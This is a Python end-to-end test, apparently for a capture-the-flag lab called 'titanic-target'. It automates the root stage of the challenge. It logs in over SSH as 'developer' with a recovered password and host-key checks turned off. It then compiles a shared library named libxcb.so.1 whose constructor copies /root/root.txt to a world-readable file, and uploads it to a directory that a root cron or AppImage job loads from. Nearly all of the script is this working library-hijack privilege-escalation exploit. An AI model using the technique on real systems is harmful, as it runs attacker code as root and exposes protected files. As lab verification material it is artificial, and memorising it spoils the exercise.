from __future__ import annotations

import os
import pathlib
import subprocess
import tempfile
import time

HOST = os.environ.get("TARGET_HOST", "titanic-target")
PASSWORD_FILE = pathlib.Path(os.environ.get("DEVELOPER_PASSWORD_FILE", "/state/developer-password"))
PASSWORD = PASSWORD_FILE.read_text(encoding="utf-8").strip()
EXPECTED_ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"].strip()
PROOF = "/home/developer/appimage-root-proof"
LIBRARY = "/opt/app/static/assets/images/libxcb.so.1"
SSH = [
    "-o", "StrictHostKeyChecking=no",
    "-o", "UserKnownHostsFile=/dev/null",
    "-o", "LogLevel=ERROR",
    "-o", "ConnectTimeout=5",
    "-o", "PreferredAuthentications=password",
    "-o", "PubkeyAuthentication=no",
]

def run(args, timeout=20):
    result = subprocess.run(args, capture_output=True, text=True, timeout=timeout)
    if result.returncode != 0:
        raise RuntimeError(f"command failed ({result.returncode}): {args!r}\\n{result.stderr}")
    return result

def ssh(command, timeout=15):
    return run(["sshpass", "-p", PASSWORD, "ssh", *SSH, f"developer@{HOST}", command], timeout)

def cleanup():
    subprocess.run(["sshpass", "-p", PASSWORD, "ssh", *SSH, f"developer@{HOST}", f"rm -f {LIBRARY} {PROOF}"], capture_output=True, text=True, timeout=15)

def main():
    assert PASSWORD_FILE.is_file(), "User-stage password recovery artifact is missing"
    assert ssh("id -u").stdout.strip() == "1000", "Root-stage test must start as developer"
    cleanup()
    source = r"""
#include <stdio.h>
#include <sys/stat.h>
__attribute__((constructor)) static void retrieve_root_flag(void) {
    FILE *src = fopen("/root/root.txt", "r");
    FILE *dst = fopen("/home/developer/appimage-root-proof", "w");
    if (src == NULL || dst == NULL) return;
    int ch;
    while ((ch = fgetc(src)) != EOF) fputc(ch, dst);
    fclose(src);
    fclose(dst);
    chmod("/home/developer/appimage-root-proof", 0644);
}
"""
    try:
        with tempfile.TemporaryDirectory(prefix="titanic-root-e2e-") as tmp:
            c_file = pathlib.Path(tmp) / "probe.c"
            so_file = pathlib.Path(tmp) / "libxcb.so.1"
            c_file.write_text(source, encoding="utf-8")
            run(["gcc", "-shared", "-fPIC", "-O2", "-o", str(so_file), str(c_file)])
            run(["sshpass", "-p", PASSWORD, "scp", *SSH, str(so_file), f"developer@{HOST}:{LIBRARY}"])
        deadline = time.monotonic() + 100
        while time.monotonic() < deadline:
            check = subprocess.run([
                "sshpass", "-p", PASSWORD, "ssh", *SSH, f"developer@{HOST}",
                f"test -s {PROOF} && cat {PROOF} && stat -c '%u:%g:%a' {PROOF}",
            ], capture_output=True, text=True, timeout=10)
            if check.returncode == 0 and check.stdout.strip():
                lines = check.stdout.splitlines()
                assert lines[0].strip() == EXPECTED_ROOT_FLAG, "Retrieved Root Flag differs from immutable release manifest"
                assert lines[1].strip() == "0:0:644", "Root proof file ownership/mode mismatch"
                print("PASS: developer uploaded the shared library through SSH")
                print("PASS: real root cron/AppImage invocation loaded the current-directory library")
                print("PASS: constructor retrieved /root/root.txt as UID 0 and exact Root Flag matched the immutable manifest")
                return
            time.sleep(2)
        raise AssertionError("Independent player path did not retrieve the exact Root Flag within 100 seconds")
    finally:
        cleanup()

if __name__ == "__main__":
    main()
